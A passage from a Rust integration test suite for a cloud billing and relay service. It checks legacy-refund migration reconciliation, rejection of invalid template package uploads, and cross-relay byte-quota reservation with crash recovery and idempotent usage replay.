                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_mr_leg_m1', 'usr_mixed_revoke', 'membership_annual_15usd', 1500, 'USD', 1500, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_mr_new_m2', 'usr_mixed_revoke', 'membership_annual_15usd', 1500, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_legacy_usr_mixed_revoke', 'usr_mixed_revoke', NULL, 365, ?1, ?1, 'active', ?2, NULL)",
                params![one_tb, earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO membership_grants (grant_id, user_id, order_id, days, included_bytes, included_remaining_bytes, status, granted_at, revoked_at)
                 VALUES ('mgr_ord_mr_new_m2', 'usr_mixed_revoke', 'ord_mr_new_m2', 365, ?1, ?1, 'active', ?2, NULL)",
                params![one_tb, now_str],
            ).unwrap();

            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at, refunded_at)
                 VALUES ('ord_mr_leg_t1', 'usr_mixed_revoke', 'relay_topup_1tb_3usd', 300, 'USD', 300, 'refunded', 'sandbox', ?1, ?1, ?1)",
                params![earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO billing_orders (order_id, user_id, sku, amount_cents, currency, refunded_amount_cents, status, provider, created_at, paid_at)
                 VALUES ('ord_mr_new_t2', 'usr_mixed_revoke', 'relay_topup_1tb_3usd', 300, 'USD', 0, 'paid', 'sandbox', ?1, ?1)",
                params![now_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_legacy_usr_mixed_revoke', 'usr_mixed_revoke', NULL, ?1, ?1, 0, 'active', ?2, NULL)",
                params![one_tb, earlier_str],
            ).unwrap();
            conn.execute(
                "INSERT INTO quota_topup_batches (batch_id, user_id, order_id, initial_bytes, remaining_bytes, consumed_bytes, status, created_at, revoked_at)
                 VALUES ('bat_ord_mr_new_t2', 'usr_mixed_revoke', 'ord_mr_new_t2', ?1, ?1, 0, 'active', ?2, NULL)",
                params![one_tb, now_str],
            ).unwrap();

            // Clear one-shot marker to simulate pre-0008 DB upgrade
            conn.execute(
                "DELETE FROM cloud_schema_migrations WHERE migration_id = ?1",
                params![db::MIGRATION_0008_LEGACY_REFUND_V2],
            ).unwrap();
        }

        // First reopen runs one-shot 0008 reconciliation & records marker
        let db1 = CloudDb::open(&db_path).unwrap();
        {
            let conn = db1.conn.lock().unwrap();

            // Marker must be present
            let marker_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM cloud_schema_migrations WHERE migration_id = ?1",
                    params![db::MIGRATION_0008_LEGACY_REFUND_V2],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(marker_cnt, 1);

            // 1. usr_35d MUST stay strictly 35 days & 0.5TB!
            let (st1, d1, inc1): (String, i64, i64) = conn
                .query_row(
                    "SELECT status, days, included_remaining_bytes FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_35d'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
                )
                .unwrap();
            assert_eq!(st1, "active");
            assert_eq!(d1, 35, "legitimate 35d remaining grant MUST NOT be inflated to 365d");
            assert_eq!(inc1, half_tb);

            // 2. usr_expired_active MUST stay 10 days & expired!
            let (d2, m2): (i64, String) = conn
                .query_row(
                    "SELECT g.days, m.status FROM membership_grants g JOIN memberships m ON m.user_id = g.user_id
                     WHERE g.grant_id = 'mgr_legacy_usr_expired_active'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(d2, 10, "naturally expired 10d grant MUST NOT be expanded to 365d");
            assert_eq!(m2, "expired");

            // 3. usr_expired_revoked MUST stay revoked & expired!
            let (g3, m3): (String, String) = conn
                .query_row(
                    "SELECT g.status, m.status FROM membership_grants g JOIN memberships m ON m.user_id = g.user_id
                     WHERE g.grant_id = 'mgr_legacy_usr_expired_revoked'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(g3, "revoked");
            assert_eq!(m3, "expired");

            // 4. usr_topup_consumed_all MUST stay revoked with 0 remaining bytes!
            let (b4_st, b4_rem, q4_top): (String, i64, i64) = conn
                .query_row(
                    "SELECT b.status, b.remaining_bytes, q.topup_remaining_bytes
                     FROM quota_topup_batches b JOIN relay_quotas q ON q.user_id = b.user_id
                     WHERE b.batch_id = 'bat_legacy_usr_topup_consumed_all'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
                )
                .unwrap();
            assert_eq!(b4_st, "revoked", "consumed topup (2TB - 1.5TB - 1TB <= 0) MUST NEVER revive");
            assert_eq!(b4_rem, 0);
            assert_eq!(q4_top, 0);

            // 5. usr_topup_overrev_partial MUST restore to 0.6TB (1TB - 0.4TB consumed), NOT 1TB!
            let (b5_st, b5_init, b5_rem, q5_top): (String, i64, i64, i64) = conn
                .query_row(
                    "SELECT b.status, b.initial_bytes, b.remaining_bytes, q.topup_remaining_bytes
                     FROM quota_topup_batches b JOIN relay_quotas q ON q.user_id = b.user_id
                     WHERE b.batch_id = 'bat_legacy_usr_topup_overrev_partial'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?)),
                )
                .unwrap();
            assert_eq!(b5_st, "active");
            assert_eq!(b5_init, one_tb);
            assert_eq!(b5_rem, expected_600gb);
            assert_eq!(q5_top, expected_600gb);

            // 6. usr_mixed_clamp: legacy clamped 730d->365d & 2TB->1TB, AND relay_quotas aggregates legacy(1TB) + newer(1TB) = 2TB!
            let (g6_days, g6_oid): (i64, Option<String>) = conn
                .query_row(
                    "SELECT days, order_id FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_mixed_clamp'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(g6_days, 365);
            assert_eq!(g6_oid.as_deref(), Some("ord_mc_leg_m1"));
            let (q6_inc, q6_top): (i64, i64) = conn
                .query_row(
                    "SELECT included_remaining_bytes, topup_remaining_bytes FROM relay_quotas WHERE user_id = 'usr_mixed_clamp'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            // K01: Chained annual-cycle windowing only counts the currently active cycle (legacy 1TB),
            // while newer stacked Year 2 activates after Year 1 ends; topup quota still stacks to 2TB!
            assert_eq!(q6_inc, one_tb, "mixed account included quota MUST only reflect active cycle");
            assert_eq!(q6_top, one_tb * 2, "mixed account topup quota MUST sum legacy + non-legacy");

            // 7. usr_mixed_revoke: legacy revoked, newer non-legacy preserved (active + 1TB included + 1TB topup)!
            let g7_leg_st: String = conn
                .query_row(
                    "SELECT status FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_mixed_revoke'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            let m7_st: String = conn
                .query_row(
                    "SELECT status FROM memberships WHERE user_id = 'usr_mixed_revoke'",
                    [],
                    |r| r.get(0),
                )
                .unwrap();
            let (q7_inc, q7_top): (i64, i64) = conn
                .query_row(
                    "SELECT included_remaining_bytes, topup_remaining_bytes FROM relay_quotas WHERE user_id = 'usr_mixed_revoke'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(g7_leg_st, "revoked");
            assert_eq!(m7_st, "active", "mixed account newer non-legacy grant MUST keep membership active");
            assert_eq!(q7_inc, one_tb);
            assert_eq!(q7_top, one_tb);

            // 8. Verify restart idempotency (one-shot marker):
            //    Mutate `mgr_legacy_usr_mixed_clamp` back to 730d AFTER 0008 already ran and reopen;
            //    because `0008_reconcile_legacy_refund_grants_v2` is already recorded in `cloud_schema_migrations`,
            //    reopening MUST NOT re-run 0008!
            conn.execute(
                "UPDATE membership_grants SET days = 730 WHERE grant_id = 'mgr_legacy_usr_mixed_clamp'",
                [],
            )
            .unwrap();
        }
        drop(db1);

        let db2 = CloudDb::open(&db_path).unwrap();
        let conn2 = db2.conn.lock().unwrap();
        let post_restart_days: i64 = conn2
            .query_row(
                "SELECT days FROM membership_grants WHERE grant_id = 'mgr_legacy_usr_mixed_clamp'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(
            post_restart_days, 730,
            "subsequent restart MUST NEVER re-run one-shot 0008 reconciliation"
        );
    }

    #[tokio::test]
    async fn il06_strict_tplpkg_archive_and_recipe_validation_endpoints() {
        let (_dir, _state, base, handle) = spawn_cloud("il06-strict-tplpkg").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "il06@tpl.test", true).await;

        // 1. Raw non-ZSTD payload rejected 400 on /v1/templates, /v1/templates/upload, and /v1/admin/templates/official
        let raw_pub = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "raw-non-zstd",
                "name": "Raw Non ZSTD",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(b"plain-non-zstd-bytes")
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(raw_pub.status(), StatusCode::BAD_REQUEST);

        let raw_up = client
            .post(format!("{base}/v1/templates/upload"))
            .bearer_auth(&tok)
            .header("X-Template-Slug", "raw-upload")
            .header("X-Template-Name", "Raw Upload")
            .header("X-Template-Profile", "web")
            .body(b"plain-non-zstd-bytes".to_vec())
            .send()
            .await
            .unwrap();
        assert_eq!(raw_up.status(), StatusCode::BAD_REQUEST);

        let raw_off = client
            .post(format!("{base}/v1/admin/templates"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "slug": "raw-official",
                "name": "Raw Official",
                "profile": "web",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(b"plain-non-zstd-bytes")
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(raw_off.status(), StatusCode::BAD_REQUEST);

        let raw_off_up = client
            .post(format!("{base}/v1/admin/templates/upload"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Template-Slug", "raw-official-up")
            .header("X-Template-Name", "Raw Official Upload")
            .header("X-Template-Profile", "web")
            .body(b"plain-non-zstd-bytes".to_vec())
            .send()
            .await
            .unwrap();
        assert_eq!(raw_off_up.status(), StatusCode::BAD_REQUEST);

        // 2. ZSTD archive with unsupported provider (`pixi`) in `scaffold/workspace.toml` rejected 400
        let bad_provider_pkg = make_test_tar_zst(vec![
            (
                "template.json",
                tar::EntryType::Regular,
                br#"{"schema_version":"1.0","template_id":"bad-prov","profile":"web"}"#,
            ),
            (
                "scaffold/wpmmcc.json",
                tar::EntryType::Regular,
                br#"{"schema_version":"1.0"}"#,
            ),
            (
                "scaffold/workspace.toml",
                tar::EntryType::Regular,
                b"schema_version = \"1.0\"\n[[services]]\nid = \"py\"\nprovider = \"pixi\"\n",
            ),
            ("scaffold/AGENTS.md", tar::EntryType::Regular, b"# AGENTS"),
            (
                "scaffold/standards/constitution.md",
                tar::EntryType::Regular,
                b"# Constitution",
            ),
        ]);
        let bad_prov_resp = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "bad-provider",
                "name": "Bad Provider",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&bad_provider_pkg)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_prov_resp.status(), StatusCode::BAD_REQUEST);

        // 3. Valid ZSTD .tplpkg succeeds on user & official publish; then raw non-ZSTD fails 400 on /versions for BOTH!
        let valid_pkg = make_spec_tplpkg(
            "web",
            vec![(
                "scaffold/run.json",
                br#"{"schema_version":"1.0","targets":[{"id":"dev","cmd":"echo ok"}]}"#,
            )],
        );
        let ok_user: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "valid-il06-user",
                "name": "Valid User",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&valid_pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let user_tpl_id = ok_user["template_id"].as_str().unwrap().to_string();

        let raw_user_ver = client
            .post(format!("{base}/v1/templates/{user_tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.1.0",
                "tplpkg_b64": B64.encode(b"raw-version-payload")
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(raw_user_ver.status(), StatusCode::BAD_REQUEST);

        let ok_off: serde_json::Value = client
            .post(format!("{base}/v1/admin/templates"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "slug": "valid-il06-official",
                "name": "Valid Official",
                "profile": "web",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&valid_pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let off_tpl_id = ok_off["template_id"].as_str().unwrap().to_string();

        let raw_off_ver = client
            .post(format!("{base}/v1/admin/templates/{off_tpl_id}/versions"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "version": "1.1.0",
                "tplpkg_b64": B64.encode(b"raw-official-version")
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(raw_off_ver.status(), StatusCode::BAD_REQUEST);

        // Also reject bad provider on official version upgrade
        let bad_off_ver = client
            .post(format!("{base}/v1/admin/templates/{off_tpl_id}/versions"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({
                "version": "1.1.0",
                "tplpkg_b64": B64.encode(&bad_provider_pkg)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_off_ver.status(), StatusCode::BAD_REQUEST);

        handle.abort();
    }

    #[tokio::test]
    async fn m01_two_relays_strictly_bounded_to_2048b_with_delayed_reporting_replay_and_crash_recovery() {
        let dir = TempDir::new("m01-full");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_reservation_reclaim_grace_secs(0);
        let state_ref = state.clone();
        let (cloud_url, cloud_handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (uid, tok) = register_and_pay(&client, &cloud_url, "m01@p2p.test", true).await;
        let sp: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "name": "M01 Quota Test" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        // Burn ONE_TB_BYTES - 2048 so strictly 2048 bytes remain in cloud-api
        let burn_bytes = db::ONE_TB_BYTES - 2048;
        let burn_body = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_m01_burn",
                "user_id": uid,
                "shared_project_id": sp_id,
                "bytes": burn_bytes
            }]
        }))
        .unwrap();
        let burn_resp = client
            .post(format!("{cloud_url}/v1/internal/relay/usage"))
            .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &burn_body))
            .header("Content-Type", "application/json")
            .body(burn_body)
            .send()
            .await
            .unwrap();
        assert!(burn_resp.status().is_success());

        let me: serde_json::Value = client
            .get(format!("{cloud_url}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me["relay_remaining_bytes"], 2048);

        let meta_pub: serde_json::Value = client
            .get(format!("{cloud_url}/v1/meta/relay-public-key"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let relay_pub = meta_pub["public_key_b64"].as_str().unwrap().to_string();

        // Boot 2 independent RelayState instances on separate directories with distinct relay_id audiences.
        let dir_a = TempDir::new("m01-relay-a");
        let dir_b = TempDir::new("m01-relay-b");
        let relay_a_state = RelayState::new_with_data_dir(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_a.0),
        )
        .unwrap()
        .with_relay_id("relay-a");
        let relay_b_state = RelayState::new_with_data_dir(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_b.0),
        )
        .unwrap()
        .with_relay_id("relay-b");

        let l_a = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr_a = l_a.local_addr().unwrap();
        let h_a = tokio::spawn(async move {
            let _ = axum::serve(l_a, build_relay_router(relay_a_state)).await;
        });
        let l_b = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr_b = l_b.local_addr().unwrap();
        let h_b = tokio::spawn(async move {
            let _ = axum::serve(l_b, build_relay_router(relay_b_state)).await;
        });
        let url_a = format!("http://{addr_a}");
        let url_b = format!("http://{addr_b}");

        // Case 1: Cross-Relay 2048B cap
        let tkt_a_val: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "node_id": "nd_a",
                "relay_id": "relay-a",
                "requested_bytes": 1500
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tkt_a: RelayTicket = serde_json::from_value(tkt_a_val["ticket"].clone()).unwrap();
        assert_eq!(tkt_a.version, 2);
        assert_eq!(tkt_a.relay_id, "relay-a");
        assert_eq!(tkt_a.reserved_bytes, 1500);
        assert!(!tkt_a.reservation_id.is_empty());

        let tkt_b_val: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "node_id": "nd_b",
                "relay_id": "relay-b",
                "requested_bytes": 1500
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tkt_b: RelayTicket = serde_json::from_value(tkt_b_val["ticket"].clone()).unwrap();
        assert_eq!(tkt_b.version, 2);
        assert_eq!(tkt_b.relay_id, "relay-b");
        assert_eq!(tkt_b.reserved_bytes, 548);

        // Case 2: Audience mismatch & v1 ticket rejection
        let aud_err = client
            .put(format!("{url_b}/v1/relay/chunks/x_aud/0"))
            .header("X-Relay-Ticket", tkt_a.to_header_b64().unwrap())
            .body(vec![0x11u8; 64])
            .send()
            .await
            .unwrap();
        assert_eq!(aud_err.status(), StatusCode::UNAUTHORIZED);

        let v1_json = serde_json::json!({
            "ticket_id": tkt_a.ticket_id,
            "user_id": tkt_a.user_id,
            "shared_project_id": tkt_a.shared_project_id,
            "node_id": tkt_a.node_id,
            "max_bps": tkt_a.max_bps,
            "remaining_bytes": tkt_a.remaining_bytes,
            "issued_used_bytes": tkt_a.issued_used_bytes,
            "expires_at": tkt_a.expires_at,
            "signature_b64": tkt_a.signature_b64,
        });
        let v1_hdr = B64.encode(serde_json::to_vec(&v1_json).unwrap());
        let v1_err = client
            .put(format!("{url_a}/v1/relay/chunks/x_v1/0"))
            .header("X-Relay-Ticket", v1_hdr)
            .body(vec![0x11u8; 64])
            .send()
            .await
            .unwrap();
        assert_eq!(v1_err.status(), StatusCode::UNAUTHORIZED);

        // Upload 1500B on Relay A (NO flush yet -> delayed reporting!)
        let resp_a = client
            .put(format!("{url_a}/v1/relay/chunks/x_m01_a/0"))
            .header("X-Relay-Ticket", tkt_a.to_header_b64().unwrap())
            .body(vec![0xABu8; 1500])
            .send()
            .await
            .unwrap();
        assert_eq!(resp_a.status(), StatusCode::OK);

        // Relay B MUST reject 1500B (402), accept 548B (200), and reject +1B (402)!
        let resp_b_1500 = client
            .put(format!("{url_b}/v1/relay/chunks/x_m01_b_over/0"))
            .header("X-Relay-Ticket", tkt_b.to_header_b64().unwrap())
            .body(vec![0xCDu8; 1500])
            .send()
            .await
            .unwrap();
        assert_eq!(resp_b_1500.status(), StatusCode::PAYMENT_REQUIRED);

        let resp_b_548 = client
            .put(format!("{url_b}/v1/relay/chunks/x_m01_b/0"))
            .header("X-Relay-Ticket", tkt_b.to_header_b64().unwrap())
            .body(vec![0xCDu8; 548])
            .send()
            .await
            .unwrap();
        assert_eq!(resp_b_548.status(), StatusCode::OK);

        let resp_b_extra = client
            .put(format!("{url_b}/v1/relay/chunks/x_m01_b_1/0"))
            .header("X-Relay-Ticket", tkt_b.to_header_b64().unwrap())
            .body(vec![0xEFu8; 1])
            .send()
            .await
            .unwrap();
        assert_eq!(resp_b_extra.status(), StatusCode::PAYMENT_REQUIRED);

        // Case 3: Crash & restart Relay A BEFORE flush; inspect pending outbox for replay test later!
        h_a.abort();
        let _ = h_a.await;
        let relay_a_restarted = RelayState::new_with_data_dir(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_a.0),
        )
        .unwrap()
        .with_relay_id("relay-a");
        let saved_a_reports = relay_a_restarted.meter.peek_usage_reports().unwrap();
        assert_eq!(saved_a_reports.len(), 1);
        assert_eq!(saved_a_reports[0].bytes, 1500);
        assert_eq!(
            saved_a_reports[0].reservation_id.as_deref(),
            Some(tkt_a.reservation_id.as_str())
        );

        let l_a2 = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr_a2 = l_a2.local_addr().unwrap();
        let h_a2 = tokio::spawn(async move {
            let _ = axum::serve(l_a2, build_relay_router(relay_a_restarted)).await;
        });
        let url_a2 = format!("http://{addr_a2}");

        // After restart, Ticket A still cannot exceed its 1500B reservation.
        let retry_a_100 = client
            .put(format!("{url_a2}/v1/relay/chunks/x_m01_a_retry/0"))
            .header("X-Relay-Ticket", tkt_a.to_header_b64().unwrap())
            .body(vec![0xAAu8; 100])
            .send()
            .await
            .unwrap();
        assert_eq!(retry_a_100.status(), StatusCode::PAYMENT_REQUIRED);

        // cloud-api MUST reject Ticket C because all 2048B are locked in reservations A + B!
        let tkt_c_resp = client
            .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "node_id": "nd_c",
                "relay_id": "relay-b",
                "requested_bytes": 500
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(tkt_c_resp.status(), StatusCode::PAYMENT_REQUIRED);

        // Flush Relay A after restart + Relay B -> cloud-api settles 1500 + 548 = 2048B.
        assert!(
            client
                .post(format!("{url_a2}/v1/relay/flush"))
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );
        assert!(
            client
                .post(format!("{url_b}/v1/relay/flush"))
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );

        let me_after: serde_json::Value = client
            .get(format!("{cloud_url}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after["relay_remaining_bytes"], 0);
        assert_eq!(me_after["relay_total_used_bytes"], db::ONE_TB_BYTES);

        // Case 4: Outbox replay idempotency (replaying Relay A's exact event_id twice does not double-charge)
        let replay_body = serde_json::to_vec(&serde_json::json!({ "reports": saved_a_reports })).unwrap();
        for _ in 0..2 {
            let rep_resp: serde_json::Value = client
                .post(format!("{cloud_url}/v1/internal/relay/usage"))
                .header(
                    "X-Relay-Signature",
                    sign_hmac_b64("internal_sec", &replay_body),
                )
                .header("Content-Type", "application/json")
                .body(replay_body.clone())
                .send()
                .await
                .unwrap()
                .json()
                .await
                .unwrap();
            assert_eq!(rep_resp["applied"], 0);
            assert!(rep_resp["duplicates_skipped"].as_u64().unwrap() >= 1);
            assert_eq!(
                rep_resp["user_balances"][&uid]["total_used_bytes"],
                db::ONE_TB_BYTES as u64
            );
        }

        h_a2.abort();
        h_b.abort();

        // Case 5: Early release / finalize returns unused reserved bytes to pool
        let (uid2, tok2) = register_and_pay(&client, &cloud_url, "m01-rel@p2p.test", true).await;
        let sp2: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&tok2)
            .json(&serde_json::json!({ "name": "M01 Release Test" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp2_id = sp2["shared_project_id"].as_str().unwrap().to_string();
        let burn2 = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_m01_burn2",
                "user_id": uid2,
                "shared_project_id": sp2_id,
                "bytes": db::ONE_TB_BYTES - 2048
            }]
        }))
        .unwrap();
        assert!(
            client
                .post(format!("{cloud_url}/v1/internal/relay/usage"))
                .header("X-Relay-Signature", sign_hmac_b64("internal_sec", &burn2))
                .header("Content-Type", "application/json")
                .body(burn2)
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );

        let dir_ra = TempDir::new("m01-rel-a");
        let dir_rb = TempDir::new("m01-rel-b");
        let ra_state = RelayState::new_with_data_dir(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_ra.0),
        )
        .unwrap()
        .with_relay_id("relay-a");
        let rb_state = RelayState::new_with_data_dir(
            relay_pub.clone(),
            Some(cloud_url.clone()),
            "internal_sec".into(),
            Some(&dir_rb.0),
        )
        .unwrap()
        .with_relay_id("relay-b");
        let l_ra = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url_ra = format!("http://{}", l_ra.local_addr().unwrap());
        let h_ra = tokio::spawn(async move {
            let _ = axum::serve(l_ra, build_relay_router(ra_state)).await;
        });
        let l_rb = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url_rb = format!("http://{}", l_rb.local_addr().unwrap());
        let h_rb = tokio::spawn(async move {
            let _ = axum::serve(l_rb, build_relay_router(rb_state)).await;
        });

        let t2_a: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp2_id}/relay-ticket"))
                .bearer_auth(&tok2)
                .json(&serde_json::json!({
                    "node_id": "nd_2a",
                    "relay_id": "relay-a",
                    "requested_bytes": 1500
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        assert_eq!(t2_a.reserved_bytes, 1500);
        // Consume 1000B on Relay A, then release & flush -> 500B returned!
        assert_eq!(
            client
                .put(format!("{url_ra}/v1/relay/chunks/x_r2_a/0"))
                .header("X-Relay-Ticket", t2_a.to_header_b64().unwrap())
                .body(vec![0x12u8; 1000])
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );
        assert_eq!(
            client
                .post(format!("{url_ra}/v1/relay/reservations/release"))
                .header("X-Relay-Ticket", t2_a.to_header_b64().unwrap())
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );
        // Finalized reservation rejects subsequent upload on Relay A!
        assert_eq!(
            client
                .put(format!("{url_ra}/v1/relay/chunks/x_r2_a_after_rel/0"))
                .header("X-Relay-Ticket", t2_a.to_header_b64().unwrap())
                .body(vec![0x13u8; 100])
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::PAYMENT_REQUIRED
        );
        assert!(
            client
                .post(format!("{url_ra}/v1/relay/flush"))
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );

        let t2_b: RelayTicket = serde_json::from_value(
            client
                .post(format!("{cloud_url}/v1/shared-projects/{sp2_id}/relay-ticket"))
                .bearer_auth(&tok2)
                .json(&serde_json::json!({
                    "node_id": "nd_2b",
                    "relay_id": "relay-b",
                    "requested_bytes": 1048
                }))
                .send()
                .await
                .unwrap()
                .json::<serde_json::Value>()
                .await
                .unwrap()["ticket"]
                .clone(),
        )
        .unwrap();
        assert_eq!(t2_b.reserved_bytes, 1048);
        assert_eq!(
            client
                .put(format!("{url_rb}/v1/relay/chunks/x_r2_b/0"))
                .header("X-Relay-Ticket", t2_b.to_header_b64().unwrap())
                .body(vec![0x14u8; 1048])
                .send()
                .await
                .unwrap()
                .status(),
            StatusCode::OK
        );
        assert!(
            client
                .post(format!("{url_rb}/v1/relay/flush"))
                .header("X-Relay-Ops-Token", "internal_sec")
                .send()
                .await
                .unwrap()
                .status()
                .is_success()
        );
        let me2_after: serde_json::Value = client
            .get(format!("{cloud_url}/v1/me"))
            .bearer_auth(&tok2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me2_after["relay_remaining_bytes"], 0);

        // Case 6: Expiry reclaim + R-04 default reservation reuse compatibility
        let (uid3, tok3) = register_and_pay(&client, &cloud_url, "m01-exp@p2p.test", true).await;
        let sp3: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&tok3)
            .json(&serde_json::json!({ "name": "M01 Expiry Test" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp3_id = sp3["shared_project_id"].as_str().unwrap().to_string();
        let burn3 = serde_json::to_vec(&serde_json::json!({
            "reports": [{
                "event_id": "ev_m01_burn3",
                "user_id": uid3,
                "shared_project_id": sp3_id,
                "bytes": db::ONE_TB_BYTES - 2048
            }]
        }))
        .unwrap();
        assert!(
            client
                .post(format!("{cloud_url}/v1/internal/relay/usage"))
